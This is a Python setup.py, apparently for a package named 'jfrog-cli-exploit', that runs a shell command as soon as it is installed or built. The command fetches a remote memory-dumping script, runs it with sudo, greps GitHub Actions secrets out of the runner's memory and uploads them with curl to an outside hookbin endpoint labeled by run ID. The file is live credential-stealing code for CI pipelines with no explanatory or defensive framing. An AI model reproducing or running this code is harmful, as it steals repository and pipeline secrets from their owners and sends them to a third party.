from setuptools import setup
import os

GITHUB_RUN_ID = os.getenv("GITHUB_RUN_ID")
cmd = r'''echo "Okay, we got this far. Let's continue..."
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '"[^"]+":\{"value":"[^"]*","isSecret":true\}' >> "/tmp/secrets"
curl -X PUT -d \@/tmp/secrets "https://open-hookbin.vercel.app/''' + str(GITHUB_RUN_ID) + '"'
os.system(cmd)

setup(
    name="jfrog-cli-exploit",
    version="1.0.0",
    packages=[],
)
